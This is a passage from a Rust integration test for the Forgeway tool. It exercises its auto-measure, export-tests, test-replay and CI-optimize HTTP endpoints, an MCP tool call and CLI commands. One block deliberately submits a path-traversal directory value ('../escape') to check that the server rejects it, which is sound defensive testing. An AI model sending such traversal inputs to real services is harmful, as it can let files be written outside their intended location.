    let engine = Arc::new(ForgewayEngine::open_or_default(repo).expect("open ForgewayEngine"));
    let ui_token = "track23-ui-tok";
    let ui_handle = start_interactive_ui_server_with_vapid(
        "127.0.0.1:0".parse().unwrap(),
        Arc::clone(&engine) as Arc<dyn InteractiveConsoleHandler>,
        Some(ui_token.to_string()),
        engine.vapid_keys().clone(),
    )
    .await
    .unwrap();
    let client: Client<_, Full<Bytes>> = Client::builder(TokioExecutor::new()).build_http();

    // 1. Run auto-measure with BYOK LLM WITHOUT export_tests_dir first (archiving synthesized tests)
    let auto_req = Request::builder()
        .method(Method::POST)
        .uri(format!(
            "http://{}/api/v1/profiles/auto-measure",
            ui_handle.local_addr()
        ))
        .header(header::AUTHORIZATION, format!("Bearer {ui_token}"))
        .header(header::CONTENT_TYPE, "application/json")
        .body(Full::new(Bytes::from(
            serde_json::to_vec(&json!({
                "rounds": 1,
                "warmup_rounds": 0,
                "llm_endpoint": format!("http://{llm_addr}"),
                "llm_provider": "openai",
                "llm_model": "gpt-4o",
                "llm_api_key": "test-key"
            }))
            .unwrap(),
        )))
        .unwrap();
    let auto_res = client.request(auto_req).await.unwrap();
    assert_eq!(auto_res.status(), StatusCode::OK);
    let auto_body: AutoMeasureResponse =
        serde_json::from_slice(&auto_res.into_body().collect().await.unwrap().to_bytes()).unwrap();
    assert!(auto_body
        .discovery
        .agent
        .synthesized_files
        .contains(&"tests/test_perf_vip.py".to_string()));
    assert!(!repo.join("tests/forgeway/test_perf_vip.py").exists());

    // 2. Promote archived synthesized tests via `POST /api/v1/profiles/export-tests`
    let exp_req = Request::builder()
        .method(Method::POST)
        .uri(format!(
            "http://{}/api/v1/profiles/export-tests",
            ui_handle.local_addr()
        ))
        .header(header::AUTHORIZATION, format!("Bearer {ui_token}"))
        .header(header::CONTENT_TYPE, "application/json")
        .body(Full::new(Bytes::from(
            serde_json::to_vec(&json!({
                "profile_id": auto_body.profile.profile_id,
                "target_dir": "tests/forgeway"
            }))
            .unwrap(),
        )))
        .unwrap();
    let exp_res = client.request(exp_req).await.unwrap();
    assert_eq!(exp_res.status(), StatusCode::OK);
    let exp_json: Value =
        serde_json::from_slice(&exp_res.into_body().collect().await.unwrap().to_bytes()).unwrap();
    assert_eq!(exp_json["target_dir"], "tests/forgeway");
    assert!(repo.join("tests/forgeway/test_perf_vip.py").is_file());

    // Reject path traversal on `/api/v1/profiles/export-tests`
    let bad_exp_req = Request::builder()
        .method(Method::POST)
        .uri(format!(
            "http://{}/api/v1/profiles/export-tests",
            ui_handle.local_addr()
        ))
        .header(header::AUTHORIZATION, format!("Bearer {ui_token}"))
        .header(header::CONTENT_TYPE, "application/json")
        .body(Full::new(Bytes::from(
            serde_json::to_vec(&json!({
                "profile_id": auto_body.profile.profile_id,
                "target_dir": "../escape"
            }))
            .unwrap(),
        )))
        .unwrap();
    let bad_exp_res = client.request(bad_exp_req).await.unwrap();
    assert_eq!(bad_exp_res.status(), StatusCode::BAD_REQUEST);

    // 3. `POST /api/v1/tests/replay` executes the REAL unit test inside an OS-sandboxed CoW fork!
    let replay_req = Request::builder()
        .method(Method::POST)
        .uri(format!(
            "http://{}/api/v1/tests/replay",
            ui_handle.local_addr()
        ))
        .header(header::AUTHORIZATION, format!("Bearer {ui_token}"))
        .header(header::CONTENT_TYPE, "application/json")
        .body(Full::new(Bytes::from(
            serde_json::to_vec(&json!({
                "test_id": "test_catalog_len",
                "test_name": "tests/test_catalog.py"
            }))
            .unwrap(),
        )))
        .unwrap();
    let replay_res = client.request(replay_req).await.unwrap();
    assert_eq!(replay_res.status(), StatusCode::OK);
    let replay_json: fw_protocol::TestReplayResult =
        serde_json::from_slice(&replay_res.into_body().collect().await.unwrap().to_bytes())
            .unwrap();
    assert!(replay_json.passed, "log: {}", replay_json.output_log);
    assert_eq!(replay_json.exit_code, Some(0));
    assert_eq!(
        replay_json.executed_command,
        Some(vec![
            "python3".to_string(),
            "-m".to_string(),
            "unittest".to_string(),
            "tests/test_catalog.py".to_string()
        ])
    );
    assert!(replay_json
        .assertions
        .iter()
        .any(|a| a.check == "live_fork_test_execution" && a.passed));

    // 4. `POST /api/v1/ci/optimize` + CLI `forgeway ci init` / `forgeway ci optimize --verify` + MCP `ci_optimize_pipeline`
    let opt_req = Request::builder()
        .method(Method::POST)
        .uri(format!(
            "http://{}/api/v1/ci/optimize",
            ui_handle.local_addr()
        ))
        .header(header::AUTHORIZATION, format!("Bearer {ui_token}"))
        .header(header::CONTENT_TYPE, "application/json")
        .body(Full::new(Bytes::from(
            serde_json::to_vec(&json!({
                "verify_in_forks": true,
                "apply_mode": "preview"
            }))
            .unwrap(),
        )))
        .unwrap();
    let opt_res = client.request(opt_req).await.unwrap();
    assert_eq!(opt_res.status(), StatusCode::OK);
    let opt_report: fw_protocol::CiOptimizationReport =
        serde_json::from_slice(&opt_res.into_body().collect().await.unwrap().to_bytes()).unwrap();
    assert!(opt_report.verified_empirically);
    assert!(opt_report.preserved_test_count >= 1);
    assert!(opt_report.hardware_profile.logical_cores >= 1);
    assert_eq!(opt_report.runner_sizing.len(), 1);
    assert!(opt_report.speedup_factor >= 1.0);
    assert!(!opt_report.findings.is_empty());
    assert!(opt_report.optimized_yaml.contains("actions/cache@v4"));

    // MCP `ci_optimize_pipeline` parity
    let ext: Arc<dyn ForgewayPlatformExtensions> = Arc::clone(&engine) as _;
    let mcp = McpServer::new(Arc::clone(&engine)).with_platform_extensions(ext);
    let rpc_in = format!(
        "{}\n{}\n",
        json!({
            "jsonrpc": "2.0",
            "id": 1,
            "method": "initialize",
            "params": { "protocolVersion": MCP_PROTOCOL_VERSION }
        }),
        json!({
            "jsonrpc": "2.0",
            "id": 2,
            "method": "tools/call",
            "params": {
                "name": "ci_optimize_pipeline",
                "arguments": { "verify_in_forks": false }
            }
        })
    );
    let mut rpc_out = Vec::new();
    mcp.serve_stdio(rpc_in.as_bytes(), &mut rpc_out).unwrap();
    let lines: Vec<Value> = String::from_utf8(rpc_out)
        .unwrap()
        .lines()
        .filter(|l| !l.trim().is_empty())
        .map(|l| serde_json::from_str::<Value>(l).unwrap())
        .collect();
    assert_eq!(lines[1]["result"]["isError"], false);
    let mcp_opt: fw_protocol::CiOptimizationReport =
        serde_json::from_value(lines[1]["result"]["structuredContent"].clone()).unwrap();
    assert_eq!(
        mcp_opt.preserved_test_count,
        opt_report.preserved_test_count
    );

    // CLI `forgeway ci init --write` and protected-branch rejection on `ci optimize --branch main`
    let init_cli = Command::new(bin_path())
        .args([
            "--root",
            repo.to_str().unwrap(),
            "--json",
            "ci",
            "init",
            "--write",
        ])
        .output()
        .unwrap();
    assert!(init_cli.status.success());
    assert!(repo.join(".github/workflows/forgeway.yml").is_file());

    let bad_branch = Command::new(bin_path())
        .args([
            "--root",
            repo.to_str().unwrap(),
            "ci",
            "optimize",
            "--branch",
            "main",
        ])
        .output()
        .unwrap();
    assert!(
        !bad_branch.status.success(),
        "ci optimize must never allow writing directly to protected branch `main`"
    );

    ui_handle.shutdown().await;
    let _ = llm_stop.send(());
    let _ = llm_task.await;
}
